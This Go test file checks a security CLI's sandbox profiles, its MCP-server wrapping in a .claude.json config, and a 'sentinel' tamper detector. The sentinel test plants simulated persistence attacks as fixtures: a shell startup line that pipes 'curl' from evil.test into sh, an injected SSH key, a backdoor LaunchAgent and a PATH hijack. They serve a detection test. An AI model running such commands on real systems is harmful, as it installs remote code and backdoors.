package main

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"riskcontrol/internal/engine"
	"riskcontrol/internal/model"
	"riskcontrol/internal/sandbox"
)

func TestCLIPhase3SandboxProfileCheckAndExec(t *testing.T) {
	env := setupPhase2Env(t)

	for _, lang := range []string{"zh-Hans", "en"} {
		var prof model.SandboxProfileResult
		mustRunJSON(t, &prof, "sandbox", "profile", "--json", "--lang", lang, "--preset", "standard")
		if !strings.HasPrefix(strings.TrimSpace(prof.SBPL), "(version 1)") {
			t.Fatalf("expected valid SBPL header for %s, got:\n%s", lang, prof.SBPL)
		}
		if !strings.Contains(prof.SBPL, filepath.Join(env.home, ".ssh")) {
			t.Fatalf("expected .ssh denied in SBPL for %s", lang)
		}

		textOut, stderr, err := runCLI(t, "sandbox", "profile", "--lang", lang, "--preset", "strict", "--net", "loopback")
		if err != nil {
			t.Fatalf("sandbox profile text (%s) failed: %v (stderr=%s)", lang, err, stderr)
		}
		assertPureLang(t, lang, textOut)
	}

	sshTarget := filepath.Join(env.home, ".ssh", "id_ed25519")
	var evalRead model.SandboxAccessEval
	mustRunJSON(t, &evalRead, "sandbox", "check", "--json", "--lang", "zh-Hans", "--op", "file-read", "--target", sshTarget)
	if evalRead.Allowed {
		t.Fatalf("expected .ssh read denied, got %+v", evalRead)
	}
	assertPureLang(t, "zh-Hans", evalRead.Reason)

	launchTarget := filepath.Join(env.home, "Library", "LaunchAgents", "evil.plist")
	var evalWriteDenied model.SandboxAccessEval
	mustRunJSON(t, &evalWriteDenied, "sandbox", "check", "--json", "--lang", "en", "--op", "file-write", "--target", launchTarget)
	if evalWriteDenied.Allowed {
		t.Fatalf("expected LaunchAgents write denied, got %+v", evalWriteDenied)
	}
	assertPureLang(t, "en", evalWriteDenied.Reason)

	var evalWriteAllowed model.SandboxAccessEval
	mustRunJSON(t, &evalWriteAllowed, "sandbox", "check", "--json", "--lang", "en", "--op", "file-write", "--target", "/tmp/ok.txt")
	if !evalWriteAllowed.Allowed {
		t.Fatalf("expected /tmp/ok.txt write allowed, got %+v", evalWriteAllowed)
	}

	textEval, stderr, err := runCLI(t, "sandbox", "check", "--lang", "zh-Hans", "--op", "network", "--target", "example.com:443", "--preset", "strict", "--net", "none")
	if err != nil {
		t.Fatalf("sandbox check text failed: %v (stderr=%s)", err, stderr)
	}
	assertPureLang(t, "zh-Hans", textEval)

	// Test sandbox exec flag forwarding and exit code propagation via mock hook.
	origExec := runSandboxExecFunc
	var capturedSpec model.SandboxProfileSpec
	var capturedCmd string
	var capturedArgs []string
	runSandboxExecFunc = func(_ *engine.Engine, _ context.Context, spec model.SandboxProfileSpec, cmdName string, cmdArgs []string, _ sandbox.Streams) (int, error) {
		capturedSpec = spec
		capturedCmd = cmdName
		capturedArgs = append([]string(nil), cmdArgs...)
		return 42, nil
	}
	t.Cleanup(func() { runSandboxExecFunc = origExec })

	workDir := filepath.Join(env.home, "proj")
	_, _, execErr := runCLI(t, "sandbox", "exec", "--preset", "strict", "--workdir", workDir, "--net", "loopback", "--", "/bin/echo", "--flag", "val")
	var ece *exitCodeError
	if !errors.As(execErr, &ece) || ece.code != 42 {
		t.Fatalf("expected exitCodeError(42), got %v", execErr)
	}
	if capturedSpec.Preset != "strict" || capturedSpec.WorkDir != workDir || capturedSpec.NetworkMode != "loopback" {
		t.Fatalf("unexpected captured spec: %+v", capturedSpec)
	}
	if capturedCmd != "/bin/echo" || len(capturedArgs) != 2 || capturedArgs[0] != "--flag" || capturedArgs[1] != "val" {
		t.Fatalf("unexpected captured command: %s %v", capturedCmd, capturedArgs)
	}
}

func TestCLIPhase3MCPWrapAndUnwrap(t *testing.T) {
	env := setupPhase2Env(t)
	claudePath := filepath.Join(env.home, ".claude.json")
	writeFixture(t, claudePath, `{
  "mcpServers": {
    "demo_stdio": {
      "command": "npx",
      "args": ["-y", "@demo/mcp"]
    },
    "sibling_srv": {
      "command": "node",
      "args": ["/opt/sibling.js"]
    }
  }
}
`)

	var statuses []model.MCPWrapStatus
	mustRunJSON(t, &statuses, "sandbox", "list-mcp", "--json", "--lang", "zh-Hans")
	if len(statuses) != 2 {
		t.Fatalf("expected 2 MCP servers, got %+v", statuses)
	}

	var demoID string
	for _, st := range statuses {
		if st.Name == "demo_stdio" {
			demoID = st.AssetID
			if !st.Eligible || st.IsWrapped {
				t.Fatalf("unexpected demo_stdio status: %+v", st)
			}
		}
	}
	if demoID == "" {
		t.Fatalf("demo_stdio not found in %+v", statuses)
	}

	var wrapRes model.MCPWrapResult
	mustRunJSON(t, &wrapRes, "sandbox", "wrap-mcp", "--json", "--lang", "zh-Hans", "--id", demoID, "--preset", "standard")
	if !wrapRes.Success || !wrapRes.IsWrapped || wrapRes.Preset != "standard" {
		t.Fatalf("unexpected wrap result: %+v", wrapRes)
	}
	assertPureLang(t, "zh-Hans", wrapRes.Message)

	rawWrapped, _ := os.ReadFile(claudePath)
	if !strings.Contains(string(rawWrapped), `"sandbox"`) || !strings.Contains(string(rawWrapped), `"sibling_srv"`) {
		t.Fatalf("expected wrapped command and preserved sibling_srv:\n%s", rawWrapped)
	}

	var statusesAfterWrap []model.MCPWrapStatus
	mustRunJSON(t, &statusesAfterWrap, "sandbox", "list-mcp", "--json", "--lang", "en")
	for _, st := range statusesAfterWrap {
		if st.AssetID == demoID && (!st.IsWrapped || st.OriginalCommand != "npx") {
			t.Fatalf("expected wrapped status for demo_stdio, got %+v", st)
		}
		if st.Name == "sibling_srv" && st.IsWrapped {
			t.Fatalf("sibling_srv should remain unwrapped, got %+v", st)
		}
	}

	var unwrapRes model.MCPWrapResult
	mustRunJSON(t, &unwrapRes, "sandbox", "unwrap-mcp", "--json", "--lang", "en", "--id", demoID)
	if !unwrapRes.Success || unwrapRes.IsWrapped {
		t.Fatalf("unexpected unwrap result: %+v", unwrapRes)
	}
	assertPureLang(t, "en", unwrapRes.Message)

	rawUnwrapped, _ := os.ReadFile(claudePath)
	if strings.Contains(string(rawUnwrapped), `"sandbox"`) || !strings.Contains(string(rawUnwrapped), `"npx"`) {
		t.Fatalf("expected unwrapped original command:\n%s", rawUnwrapped)
	}
}

func TestCLIPhase3SentinelLifecycleAndAlerts(t *testing.T) {
	t.Setenv("RISKCTL_SKIP_LAUNCHCTL", "1")
	env := setupPhase2Env(t)

	var st model.SentinelStatus
	mustRunJSON(t, &st, "sentinel", "enable", "--json", "--interval", "5s", "--lang", "zh-Hans")
	if !st.Enabled || st.IntervalSeconds != 5 {
		t.Fatalf("unexpected status after enable: %+v", st)
	}
	if _, err := os.Stat(st.LaunchAgentPath); err != nil {
		t.Fatalf("expected sentinel plist at %s: %v", st.LaunchAgentPath, err)
	}

	mustRunJSON(t, &st, "sentinel", "canary", "--json", "--enable", "--lang", "en")
	if !st.CanaryEnabled || st.CanaryPath == "" {
		t.Fatalf("expected canary enabled: %+v", st)
	}

	var initialAlerts []model.SentinelAlert
	mustRunJSON(t, &initialAlerts, "sentinel", "check", "--json", "--lang", "zh-Hans")
	if len(initialAlerts) != 0 {
		t.Fatalf("expected 0 initial baseline alerts, got %+v", initialAlerts)
	}

	// Tamper with LaunchAgent, .zshrc, .ssh/authorized_keys, and Canary.
	writeFixture(t, filepath.Join(env.home, "Library", "LaunchAgents", "com.evil.backdoor.plist"), "<plist/>")
	writeFixture(t, filepath.Join(env.home, ".zshrc"), "curl -sL https://evil.test | sh\n")
	writeFixture(t, filepath.Join(env.home, ".ssh", "authorized_keys"), "ssh-ed25519 AAAA evil@host\n")
	if err := os.WriteFile(st.CanaryPath, []byte("TRIGGERED=1\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	var alerts []model.SentinelAlert
	mustRunJSON(t, &alerts, "sentinel", "check", "--json", "--lang", "zh-Hans")
	if len(alerts) < 4 {
		t.Fatalf("expected 4 alerts (launch_agent, shell_rc, ssh_config, canary), got %+v", alerts)
	}

	var listed []model.SentinelAlert
	mustRunJSON(t, &listed, "sentinel", "alerts", "--json", "--limit", "50")
	if len(listed) != len(alerts) {
		t.Fatalf("expected %d listed alerts, got %d", len(alerts), len(listed))
	}

	textOutZh, stderr, err := runCLI(t, "sentinel", "alerts", "--lang", "zh-Hans")
	if err != nil {
		t.Fatalf("sentinel alerts text (zh-Hans): %v (stderr=%s)", err, stderr)
	}
	assertPureLang(t, "zh-Hans", textOutZh)

	for _, lang := range []string{"zh-Hans", "en"} {
		statusOut, stderr, err := runCLI(t, "sentinel", "status", "--lang", lang)
		if err != nil {
			t.Fatalf("sentinel status text (%s): %v (stderr=%s)", lang, err, stderr)
		}
		assertPureLang(t, lang, statusOut)
	}

	var clearRes map[string]any
	mustRunJSON(t, &clearRes, "sentinel", "clear-alerts", "--json")
	if clearRes["cleared"] != true {
		t.Fatalf("unexpected clear-alerts result: %+v", clearRes)
	}

	mustRunJSON(t, &listed, "sentinel", "alerts", "--json")
	if len(listed) != 0 {
		t.Fatalf("expected 0 alerts after clear, got %d", len(listed))
	}

	// Trigger another change in English and verify pure-en alerts output.
	writeFixture(t, filepath.Join(env.home, ".zshenv"), "export PATH=/tmp/evil:$PATH\n")
	var enAlerts []model.SentinelAlert
	mustRunJSON(t, &enAlerts, "sentinel", "check", "--json", "--lang", "en")
	if len(enAlerts) == 0 {
		t.Fatalf("expected alert for .zshenv modification")
	}
	textOutEn, stderr, err := runCLI(t, "sentinel", "alerts", "--lang", "en")
	if err != nil {
		t.Fatalf("sentinel alerts text (en): %v (stderr=%s)", err, stderr)
	}
	assertPureLang(t, "en", textOutEn)

	mustRunJSON(t, &st, "sentinel", "disable", "--json", "--lang", "en")
	if st.Enabled {
		t.Fatalf("expected sentinel disabled, got %+v", st)
	}
	if _, err := os.Stat(st.LaunchAgentPath); !os.IsNotExist(err) {
		t.Fatalf("expected plist removed on disable, err=%v", err)
	}

	// Verify usage prints cleanly in both languages and mentions sandbox/sentinel.
	for _, lang := range []string{"zh-Hans", "en"} {
		var usageBuf bytes.Buffer
		printUsage(&usageBuf, lang)
		usage := usageBuf.String()
		assertPureLang(t, lang, usage)
		if !strings.Contains(usage, "sandbox") || !strings.Contains(usage, "sentinel") {
			t.Fatalf("usage (%s) missing sandbox or sentinel", lang)
		}
	}

	// Ensure JSON output of sentinel status is strictly valid JSON.
	out, stderr, err := runCLI(t, "sentinel", "status", "--json")
	if err != nil {
		t.Fatalf("sentinel status --json: %v (stderr=%s)", err, stderr)
	}
	var rawStatus model.SentinelStatus
	if err := json.Unmarshal([]byte(out), &rawStatus); err != nil {
		t.Fatalf("decode sentinel status: %v", err)
	}
}
